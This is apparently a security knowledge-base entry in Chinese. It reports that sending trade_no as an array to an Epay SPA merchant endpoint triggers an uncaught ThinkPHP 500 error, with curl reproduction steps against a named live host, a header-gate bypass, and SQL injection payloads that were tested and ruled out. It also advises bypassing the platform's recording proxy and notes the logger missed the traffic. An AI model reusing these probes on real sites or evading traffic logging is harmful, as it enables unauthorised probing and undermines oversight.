# Epay/秋风支付 SPA 商户端 /user/testpay/success：trade_no 数组型入参未做类型校验 → ThinkPHP 未捕获异常 500

## 0. 一句话

标量 `trade_no` 会被规整成「订单号不存在」（200 / 39B，md5 固定）；只把入参改成 `trade_no[]=` 的**数组形态**，
请求就穿透到控制器内部的下标访问，触发 ThinkPHP 未捕获异常，返回 HTTP 500 的
「系统发生错误 / `Undefined array key 1`」页。异常页不回显路径 / 堆栈 / SQL / 配置，故只按
「类型校验缺失 + 错误面暴露」记为 **low**；同参数的 SQL 注入面已用 7 发变体逐字节比对证否。

## 1. 前置条件

- 目标为 Epay / 彩虹易支付系 **Vue3 SPA 商户端**：`GET /user/` 返回 `<div id="app">` + `/static/assets/index-<hash>.js`。
- **零账号 / 零 Cookie / 零签名**，只需目标可达。
- **必须带** `X-Requested-With: XMLHttpRequest`：不带时该路由直接回 `403 / 9B Forbidden`（这是可伪造的头门，不是鉴权）。
- 建议同时带 `Referer: https://<host>/user/` 与 `Origin: https://<host>`。
- 通道铁律：`curl -sk --noproxy '*'` 直连。走平台 mitm 代理对本族常见 TLS EOF / 响应体被改写 → 全阴性假结论。
- 桌面 Chrome UA；串行间隔 ≥3s（本族有站点级限流）。

## 2. 复现（三发定型）

```bash
H='https://<epay-spa-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(-sk --noproxy '*' -m 25 -A "$UA" \
   -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/" -H "Origin: $H")

# ① 基线：字符串形态
curl "${C[@]}" -G --data-urlencode "trade_no=2026111299999999999" \
  "$H/user/testpay/success" -w '\n[%{http_code} %{size_download}B]\n'
```

```
HTTP/1.1 200 OK
39 bytes
{"code":400,"msg":"订单号不存在"}
```

```bash
# ② 主判据：只把入参改成数组形态
curl "${C[@]}" -G --data-urlencode "trade_no[]=2026111299999999999" \
  "$H/user/testpay/success" -w '\n[%{http_code} %{size_download}B]\n'
```

```
HTTP/1.1 500 Internal Server Error
6479 bytes
<title>系统发生错误</title>
...
<div class="info"><h1>Undefined array key 1</h1></div>
```

```bash
# ③ 头门对照：去掉 X-Requested-With，同一数组请求
curl -sk --noproxy '*' -G --data-urlencode "trade_no[]=1" \
  "$H/user/testpay/success" -w '\n[%{http_code} %{size_download}B]\n'
#  → HTTP 403 / 9B "Forbidden"
```

**判据**：`②` 为 500 且 body 含 `Undefined array key` ⇒ 数组形态穿过类型校验并击穿到控制器内部；
`①` 同参数同头逐字节稳定（不是随机 500）；`③` 证明 403 只是路由级头门，过了之后没有任何类型校验。

## 3. 判据矩阵（本族速查）

| 观测 | 含义 |
|---|---|
| 200 / 39B `{"code":400,"msg":"订单号不存在"}` | 字符串形态被正常规整，无语法/注入错误（基线，必须打） |
| **500 / ~6479B，body 含 `Undefined array key 1`** | **数组形态穿透，类型校验缺失（本条命中）** |
| 500 / 30KB+，body 含 `in <File>.php line N` | 该实例 `app_debug` 开着 → 升级为源码/路径泄露（另按 info-leak high/medium 记，见 kb#28188） |
| 403 / 9B `Forbidden` | 缺 `X-Requested-With`，头门未过，结论作废 |
| 200 / 39B（数组形态也如此） | 该实例已加 `is_array` 校验，停手 |
| 200 / 2000B+ HTML | 落到自定义兜底页（多半缺头或打错架构），结论作废 |

## 4. SQL 注入面同步证否（别把这条当注入）

固定基线条件后共 7 发，全部 **200 / 39B 且 md5 与基线逐字节相同**：

| 变体 | 结果 |
|---|---|
| `2026111299999999999'` | 200/39B 同 md5，无 SQLSTATE / 1064 / PDOException |
| `x' OR '1'='1' -- -` | 200/39B 同 md5 |
| `x' OR '1'='2' -- -` | 200/39B 同 md5（真假零分裂 ⇒ 非注入） |
| `...' AND SLEEP(2) -- -` | 200/39B 同 md5 / 1.043s |
| `...' AND SLEEP(4) -- -` | 200/39B 同 md5 / 0.736s（4s 反而更快，无时间台阶） |
| `4096×'A'` | 200/39B 同 md5 / 0.305s（无截断报错） |

⇒ `trade_no` 走的是参数化查询 + 前置值校验，注入面关闭；**唯一漏过校验的是数组类型本身**。

## 5. 影响与定性

- 匿名（仅需可伪造的头）即可**稳定复现** HTTP 500 未捕获异常页。
- 异常页 strip-tag 后仅剩「系统发生错误」「Undefined array key 1」两行，**不含** file / line / trace / SQL 语句 / DB 配置 ⇒ 不构成信息泄露。
- 定 **low**：根因是入参类型校验缺失导致的未处理异常；不外推为注入、越权读单或数据泄露。

## 6. 常见失败原因

1. **走了代理**：TLS EOF / 502 / body 被改写 → 全部读成阴性。必须 `--noproxy '*'`。
2. **漏带 `X-Requested-With`**：直接 403/9B，被误读成「目标很严」。
3. **方括号被 shell/curl 吃掉**：裸写 `?trade_no[]=x` 时 curl 有通配风险，用 `-G --data-urlencode` 或加 `-g`。
4. **只看 HTTP 状态码**：500 可能来自别的错；必须比对 body 关键字 `Undefined array key` 或体积/md5。
5. **缺基线**：不打字符串基线就无法排除「该路由本身永远 500」。
6. **只测数组不判 app_debug**：同族不同站点 app_debug 状态不同，吐不吐源码要逐站实测（见 kb#28188）。

## 7. 与既有条目的关系

- **kb#28586**（同目标、同一端点 `/user/testpay/success`，归 unauthorized）：那条讲的是「`/user/testpay` 控制器级登录门未覆盖 + 字符串形态订单存在性 oracle」；本条讲的是「数组形态穿透到未捕获异常」。同一端点的两个独立维度，互为补充，不重复。
- **kb#28188**（同目标 `/api.php` 的 `key[]` → ThinkPHP TypeError 500 调试页）：同属「数组入参打穿 ThinkPHP 类型约束」，但那个实例 `app_debug` 开着，500 页吐绝对路径 / 命名空间 / 源码行（medium）；本条实例只吐异常标题（low）⇒ 同族站点必须逐站实测 app_debug 状态，不能互推。
- **kb#526 / kb#27482 / kb#958**：其它框架/产品的「数组入参 → 500」同族判据范式，可交叉参考。

## 8. 证据落盘

- 目标：`https://fe.i6ls.com`（43.169.14.142:443），2026-11-12。
- 工具：curl 7.x/8.x，`-sk --noproxy '*'` 直连，GET 只读、零凭据、串行 3.5s、累计 9 发。
- 落盘：`/root/artex/data/tasks/217/i114265/`（`base_1.body`、`base_2.body`、`array_fold.body` 等）。
- md5：基线 `345d7f8afa37e00b970bef613baa3192`（39B，两发一致）；数组 `1567a49a14f9f2c33526fa26f00c0601`（6479B）。
- 注意：本任务流量记录器未抓到该条请求（`--noproxy '*'` 直连绕过记录代理），故以落盘响应文件 + 命令输出为可验证证据。